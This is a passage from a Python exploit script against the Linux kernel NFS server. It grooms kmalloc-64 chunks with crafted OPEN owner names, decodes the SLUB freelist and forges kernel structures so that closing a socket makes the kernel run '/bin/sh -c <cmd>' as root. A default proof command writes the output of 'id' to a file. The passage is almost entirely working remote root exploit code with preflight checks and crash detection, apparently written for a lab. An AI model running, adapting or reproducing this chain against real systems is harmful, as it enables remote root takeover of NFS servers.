        raise RuntimeError("conn never landed at A in %d sockets" % self.a.conns2)

    # --------------------------------------------------------- the layouts
    def layout_A(self, raw, stamp):
        pers, persp = kl(raw, 0), kl(raw, 8)
        xp = kl(raw, 0x10)
        head = xp + XPT_USERS
        b = bytearray(CN)
        b[0x00:0x08] = pers.to_bytes(8, "little")     # cn_persession.next
        b[0x08:0x10] = persp.to_bytes(8, "little")    # cn_persession.prev
        b[0x10:0x18] = xp.to_bytes(8, "little")       # cn_xprt
        b[0x18:0x20] = head.to_bytes(8, "little")     # u.list.next  (singleton)
        b[0x20:0x28] = head.to_bytes(8, "little")     # u.list.prev
        b[0x28:0x30] = self.cumh.to_bytes(8, "little")  # u.callback
        b[0x30:0x34] = bytes(4)                       # cn_session (free)
        b[0x34:0x38] = (stamp & 0xFFFFFFFF).to_bytes(4, "little")
        b[0x38:0x40] = bytes(8)                       # cn_flags ==
        return bytes(b)                               # sub_info->complete = 0

    def layout_S(self, t, stamp):
        b = bytearray(CN)
        b[0x00:0x08] = self.shptr(t).to_bytes(8, "little")   # path
        b[0x08:0x10] = t.to_bytes(8, "little")               # argv
        b[0x10:0x18] = (t + 0x18).to_bytes(8, "little")      # envp -> {NULL}
        b[0x18:0x20] = bytes(8)                              # wait=0 retval=0
        b[0x20:0x28] = bytes(8)                              # init = NULL
        b[0x28:0x30] = bytes(8)                              # cleanup = NULL
        b[0x30:0x38] = bytes(8)                              # data = NULL
        b[0x38:0x40] = (stamp & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "little")
        return bytes(b)

    def layout_T(self, t, cmd, tag):
        """argv[0..3], "-c\\0", <tag byte>, cmd.  cmd goes at T+0x24 so a
        unique tag byte keeps every OPEN owner name distinct."""
        if b"\x00" in cmd:
            raise ValueError("NUL in cmd")
        if 0x24 + len(cmd) + 1 > 0x40:
            raise ValueError("cmd too long (%d, max 27)" % len(cmd))
        b = bytearray(CN)
        b[0x00:0x08] = self.shptr(t).to_bytes(8, "little")   # argv[0]
        b[0x08:0x10] = (t + 0x20).to_bytes(8, "little")      # argv[1] "-c"
        b[0x10:0x18] = (t + 0x24).to_bytes(8, "little")      # argv[2] cmd
        b[0x18:0x20] = bytes(8)                              # argv[3]=NULL
        b[0x20:0x23] = b"-c\x00"
        b[0x23] = tag & 0xFF
        b[0x24:0x24 + len(cmd)] = cmd
        return bytes(b)

    def shptr(self, t):
        """"/bin/sh": the rodata copy when verified, else a copy inside T."""
        if self.sh:
            return self.sh
        return t + 0x30          # fallback slot for the string inside T

    # ------------------------------------------------------------------ P3
    def make(self, kind, nonce):
        """One 64-byte OPEN owner name of a given kind.  The nonce keeps every
        owner name distinct (nfsd allocates nothing for a duplicate name) in a
        byte the kernel never reads."""
        if kind == "A":
            b = bytearray(self.layout_A(self.rawA, 0x4100 | (nonce & 0xFFF)))
        elif kind == "S":
            b = bytearray(self.layout_S(self.T, 0x5300_0000_0000 | nonce))
        else:
            b = bytearray(self.layout_T(self.T, self.a.cmd,
                                        (nonce * 7 + 1) & 0xFF))
        out = bytes(b)
        self.payloads[out] = kind
        return out

    def kind_at(self, g):
        """Kind of the payload in this chunk, tolerating the 8 bytes SLUB
        overwrites at +0x20 when the chunk is freed."""
        cur = self.kread(g, CN)
        k = self.payloads.get(cur)
        if k:
            return k
        for pay, kind in self.payloads.items():
            if pay[:0x20] == cur[:0x20] and pay[0x28:] == cur[0x28:]:
                return kind
        return None

    def is_free(self, g):
        """True while the chunk still holds exactly what our kfree left."""
        snap = self.free_snap.get(g)
        return snap is not None and self.kread(g, CN) == snap

    def targets_ok(self, want):
        return all(self.kind_at(g) == k for k, g in want.items())

    def p3_swap(self):
        L = self.log
        A, S, T = self.A, self.S, self.T
        self.rawA = self.kread(A, CN)
        if not self.conn(A):
            raise RuntimeError("A is not a conn any more")
        if not self.sh:
            raise RuntimeError("no verified /bin/sh string address")
        L("P3| conn A=%#x: cn_persession=%#x/%#x cn_xprt=%#x u.list=%#x/%#x "
          "cb=%#x flags=%d"
          % (A, kl(self.rawA, 0), kl(self.rawA, 8), kl(self.rawA, 0x10),
             kl(self.rawA, 0x18), kl(self.rawA, 0x20), kl(self.rawA, 0x28),
             self.rawA[0x38]))
        for k in ("A", "S", "T"):
            v = self.make(k, 1)
            L("P3| layout_%s: %s" % (k, " ".join("%02x" % x for x in v)))
        L("P3| layout_T carries argv[]=path/-c/cmd, cmd=%r at T+0x24, "
          "argv=%#x envp=%#x path=%#x (rodata)" % (self.a.cmd, T, T + 0x18, self.sh))
        want = {"A": A, "S": S, "T": T}

        # free T, S, A (descending address => LIFO allocation order A, S, T)
        self.free_chunks([T, S, A], "P3F")
        self.rep['phase']['freelist'] = self.freelist_tail([A, S, T])

        # The three freed chunks are consumed consecutively and ascending
        # (A, then S, then T) once the allocator loads our page, but which
        # OPEN index does that is not knowable from the protocol.  So: spray
        # layout_A only, until A has it (A is the first chunk the page hands
        # out), then S and T follow in order.
        sent = 0
        nonce = 0x100
        while sent < self.a.opens:
            st = self.open_name(self.make("A", nonce))
            nonce += 1
            sent += 1
            if st != 0:
                L("P3| OPEN st=%s at #%d (spray stops)" % (st, sent))
                break
            if self.kind_at(A) == "A":
                L("P3| A holds layout_A after %d OPEN(s)" % sent)
                break
        for kind, g in (("S", S), ("T", T)):
            for _ in range(8):
                if self.kind_at(g) == kind or sent >= self.a.opens:
                    break
                st = self.open_name(self.make(kind, nonce))
                nonce += 1
                sent += 1
        L("P3| sprayed %d 64-byte OPEN owner names ; chunk kinds now %s"
          % (sent, [(k, self.kind_at(g)) for k, g in want.items()]))

        for kind in ("S", "T", "A"):        # A last: shortest window on the list
            self.repair(want[kind], kind, "R" + kind)

        ok = self.targets_ok(want)
        for kind in ("A", "S", "T"):
            g = want[kind]
            self.hexdump(g, CN, "%s = %#x (kind=%s)"
                         % (kind, g, self.kind_at(g)))
        h = self.kread(self.head, 16)
        L("P3| xpt_users head %#x: next=%#x prev=%#x (A+0x18=%#x) -> %s"
          % (self.head, kl(h, 0), kl(h, 8), A + 0x18,
             "consistent" if kl(h, 0) == kl(h, 8) == A + 0x18 else "BROKEN"))
        cur = self.kread(A, CN)
        L("P3| A fields: list=%#x/%#x cb=%#x(%s) flags=%d complete=%#x"
          % (kl(cur, 0x18), kl(cur, 0x20), kl(cur, 0x28),
             "call_usermodehelper_exec_work" if kl(cur, 0x28) == self.cumh
             else "WRONG", k32(cur, 0x38), kl(cur, 0x38)))
        self.rep['phase'][3] = dict(
            ok=bool(ok), opens=sent,
            chunks={k: dict(addr="%#x" % g, kind=self.kind_at(g),
                            hex=self.kread(g, CN)[:24].hex())
                    for k, g in want.items()},
            head=dict(addr="%#x" % self.head, next="%#x" % kl(h, 0),
                      prev="%#x" % kl(h, 8)))
        if not ok:
            raise RuntimeError("layouts not in place")
        if kl(h, 0) != A + 0x18 or kl(h, 8) != A + 0x18:
            raise RuntimeError("xpt_users head does not point at A")
        if kl(cur, 0x28) != self.cumh or kl(cur, 0x38) != 0:
            raise RuntimeError("A's callback/complete fields are wrong")

    def repair(self, g, kind, tag):
        """Make chunk g hold a layout_<kind> payload (unique nonce), using the
        measured state of the chunk, never freeing it twice."""
        L = self.log
        for att in range(6):
            k = self.kind_at(g)
            if k == kind:
                L("%s| %#x holds layout_%s (%d step(s))" % (tag, g, kind, att))
                return True
            if self.is_free(g):
                L("%s| %#x is on the freelist -> OPEN(layout_%s) until it lands"
                  % (tag, g, kind))
                for k in range(48):
                    self.open_name(self.make(kind, 0x800 + att * 48 + k))
                    if self.kind_at(g) == kind:
                        break
                continue
            if k:
                L("%s| %#x holds layout_%s -> kfree + ONE OPEN(layout_%s)"
                  % (tag, g, k, kind))
            else:
                L("%s| [!] %#x holds foreign data %s -> kfree + OPEN "
                  "(last resort)" % (tag, g, self.kread(g, 16).hex()))
                self.rep['risks'].append("foreign data in %#x" % g)
            self.free_chunks([g], "%s%d" % (tag, att))
            st = self.open_name(self.make(kind, 0x900 + att))
            L("%s|   OPEN st=%s" % (tag, st))
            time.sleep(self.a.settle)
        return self.kind_at(g) == kind

    def freelist_tail(self, addrs):
        """Derive s->random from the three consecutive frees and walk the
        encoded kmalloc-64 freelist (freepointer at +0x20)."""
        L = self.log
        a0, a1, a2 = addrs
        try:
            s0 = kl(self.kread(a0 + 0x20, 8), 0)
            s1 = kl(self.kread(a1 + 0x20, 8), 0)
        except ValueError:
            return dict(ok=False, why="unreadable")
        r0 = s0 ^ a1 ^ swab(a0 + 0x20)
        r1 = s1 ^ a2 ^ swab(a1 + 0x20)
        L("P3| freelist: stored(%#x)=%#x -> next %#x, random'=%#x ; "
          "stored(%#x)=%#x -> next %#x, random''=%#x ; match=%s"
          % (a0, s0, a1, r0, a1, s1, a2, r1, r0 == r1))
        self.rnd = r0 if r0 == r1 else r0
        free, cur, guard = [], a2, 0
        while cur and guard < 64:
            guard += 1
            free.append(cur)
            try:
                v = kl(self.kread(cur + 0x20, 8), 0)
            except ValueError:
                break
            nxt = v ^ self.rnd ^ swab(cur + 0x20)
            if not canon(nxt) or (nxt & 0x3F) or nxt in free:
                break
            cur = nxt
        L("P3| freelist tail from %#x (after A,S,T): %d chunks: %s"
          % (a2, len(free), " ".join("%#x" % x for x in free[:14])))
        return dict(chain_ok=bool(r0 == r1), random="%#x" % self.rnd,
                    tail=["%#x" % x for x in free])

    # ------------------------------------------------------------------ P4
    def p4_trigger(self):
        L = self.log
        A, S, T = self.A, self.S, self.T
        L("P4| pre-trigger state")
        for g in (A, S, T):
            self.hexdump(g, CN, "%#x" % g)
        self.hexdump(self.head, 16, "xpt_users head")
        # preflight: revalidate every field the kernel will read on the close
        a = self.kread(A, CN)
        s_ = self.kread(S, CN)
        t = self.kread(T, CN)
        hh = self.kread(self.head, 16)
        cmd = self.a.cmd
        checks = [
            ("head.next == A+0x18", kl(hh, 0) == A + 0x18),
            ("head.prev == A+0x18", kl(hh, 8) == A + 0x18),
            ("A.list.next == head", kl(a, 0x18) == self.head),
            ("A.list.prev == head", kl(a, 0x20) == self.head),
            ("A.callback == call_usermodehelper_exec_work",
             kl(a, 0x28) == self.cumh),
            ("A.complete (u+0x20 == A+0x38) == 0", kl(a, 0x38) == 0),
            ("S.path == /bin/sh", kl(s_, 0x00) == self.sh),
            ("S.argv == T", kl(s_, 0x08) == T),
            ("S.envp == T+0x18 (a NULL)", kl(s_, 0x10) == T + 0x18),
            ("S.wait == 0", kl(s_, 0x18) == 0),
            ("S.init == 0", kl(s_, 0x20) == 0),
            ("S.cleanup == 0", kl(s_, 0x28) == 0),
            ("T.argv[0] == /bin/sh", kl(t, 0x00) == self.sh),
            ("T.argv[1] == T+0x20 (\"-c\")", kl(t, 0x08) == T + 0x20),
            ("T.argv[2] == T+0x24 (cmd)", kl(t, 0x10) == T + 0x24),
            ("T.argv[3] == NULL", kl(t, 0x18) == 0),
            ("T[0x20] == \"-c\\0\"", t[0x20:0x23] == b"-c\x00"),
            ("T[0x24] == cmd %r" % cmd, t[0x24:0x24 + len(cmd)] == cmd),
            ("rodata[%#x] == \"/bin/sh\\0\"" % self.sh,
             self.kread(self.sh, 8) == b"/bin/sh\x00"),
        ]
        for name, good in checks:
            L("P4| preflight %-52s %s" % (name, "OK" if good else "FAIL"))
        self.rep['phase']['preflight'] = {n: bool(g) for n, g in checks}
        if not all(g for _, g in checks):
            raise RuntimeError("preflight failed")
        proof = self.a.proof
        try:
            os.unlink(proof)
        except OSError:
            pass
        d0 = self.dmesg()
        n0 = len(d0)
        L("P4| closing socket X only (xprt %#x), %d dmesg lines before"
          % (kl(self.kread(A, 0x18), 0x10), n0))
        self.x.s.close()
        self.x.s = None
        self.socks.remove(self.x)
        time.sleep(self.a.wait)
        got = None
        try:
            got = open(proof, "rb").read().decode("latin1", "replace")
        except OSError as e:
            got = None
            L("P4| proof file %s: %s" % (proof, e))
        L("P4| proof file %s -> %r" % (proof, got))
        d1 = self.dmesg()
        new = d1[n0:] if len(d1) >= n0 else d1
        bad = [l for l in new if any(k in l for k in
                                     ("BUG", "Oops", "list_del", "corruption",
                                      "general protection", "SLUB", "RIP:",
                                      "WARNING", "Call Trace", "unable to handle"))]
        L("P4| %d new dmesg lines, %d suspicious" % (len(new), len(bad)))
        for l in new[-12:]:
            L("P4|   %s" % l)
        for l in bad[-8:]:
            L("P4|   [!] %s" % l)
        post = {}
        for g in (A, S, T):
            try:
                post["%#x" % g] = self.kread(g, CN)
            except ValueError:
                post["%#x" % g] = b""
        for g, v in post.items():
            L("P4| post %s: %s" % (g, " ".join("%02x" % b for b in v)))
        L("P4| A+0x18/+0x20 after the walk: %#x/%#x (list_del_init leaves "
          "self-links)" % (kl(post["%#x" % A], 0x18), kl(post["%#x" % A], 0x20)))
        alive = self.alive()
        L("P4| guest alive after the trigger: %s" % alive)
        self.rep['phase'][4] = dict(
            proof=got, new_dmesg=new[-12:], suspicious=bad[-8:],
            post={k: v.hex() for k, v in post.items()}, alive=alive,
            uid0=bool(got and "uid=0" in got))
        if got and "uid=0" in got and not bad:
            L("P4| *** SUCCESS: /bin/sh -c %r ran as root ***"
              % self.a.cmd.decode())
        elif got:
            L("P4| *** proof written but dmesg shows %d suspicious lines ***" % len(bad))
        else:
            L("P4| *** FAILURE: no proof file ***")

    def dmesg(self):
        try:
            return subprocess.run(["dmesg"], capture_output=True, text=True,
                                  timeout=30).stdout.splitlines()
        except Exception as e:
            return ["dmesg failed: %r" % e]

    def alive(self):
        try:
            self.nf.xid += 1
            r = F.walk(self.call(self.nf, [F.sequence(self.carrier,
                                                      self.car_seqid(), 0, 0)]))[0]
            return r
        except Exception as e:
            return "dead: %r" % (e,)

    # ------------------------------------------------------------------ run
    def run(self):
        t0 = time.time()
        try:
            self.p0_recon()
            self.phase_reached = 0
            if self.a.phase >= 1:
                self.phase_reached = 1
                self.p1_bait()
            if self.a.phase >= 2:
                self.phase_reached = 2
                self.p2_anchor()
            if self.a.phase >= 3:
                self.phase_reached = 3
                self.p3_swap()
            if self.a.phase >= 4:
                self.phase_reached = 4
                self.p4_trigger()
        except Exception as e:
            self.log("[!] ABORT in phase %d: %r" % (self.phase_reached, e))
            import traceback
            traceback.print_exc()
            self.rep['error'] = repr(e)
            self.rep['error_phase'] = self.phase_reached
            d = self.dmesg()
            bad = [l for l in d[-200:] if any(k in l for k in
                                             ("BUG", "Oops", "list_del", "SLUB",
                                              "RIP:", "Call Trace"))]
            self.log("[!] dmesg suspicious: %s" % (bad[-6:] or "none"))
            self.rep['abort_dmesg'] = bad[-6:]
        self.rep['elapsed'] = round(time.time() - t0, 1)
        with open(self.a.json, "w") as fh:
            json.dump(self.rep, fh, indent=1)
        self.log("[*] done in %.1fs, phase %d, %d sockets open, report %s"
                 % (time.time() - t0, self.phase_reached, len(self.socks),
                    self.a.json))
        if self.a.hold:
            self.log("[*] holding %ds with the sockets open" % self.a.hold)
            time.sleep(self.a.hold)
        return 0 if not self.rep.get('error') else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--phase", type=int, default=4)
    ap.add_argument("--slots", type=int, default=F.NSLOTS)
    ap.add_argument("--uid1", type=int, default=1000)
    ap.add_argument("--opens", type=int, default=160)
    ap.add_argument("--conns2", type=int, default=96)
    ap.add_argument("--cmd", default="/bin/id>/home/lab/PWNED")
    ap.add_argument("--proof", default="/home/lab/PWNED")
    ap.add_argument("--wait", type=float, default=2.0)
    ap.add_argument("--settle", type=float, default=0.02)
    ap.add_argument("--hold", type=int, default=0)
    ap.add_argument("--log", default=os.path.join(HERE, "chain_fable.log"))
    ap.add_argument("--json", default=os.path.join(HERE, "chain_fable.json"))
    a = ap.parse_args()
    a.cmd = a.cmd.encode()
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    return Chain(a).run()


if __name__ == "__main__":
    sys.exit(main())
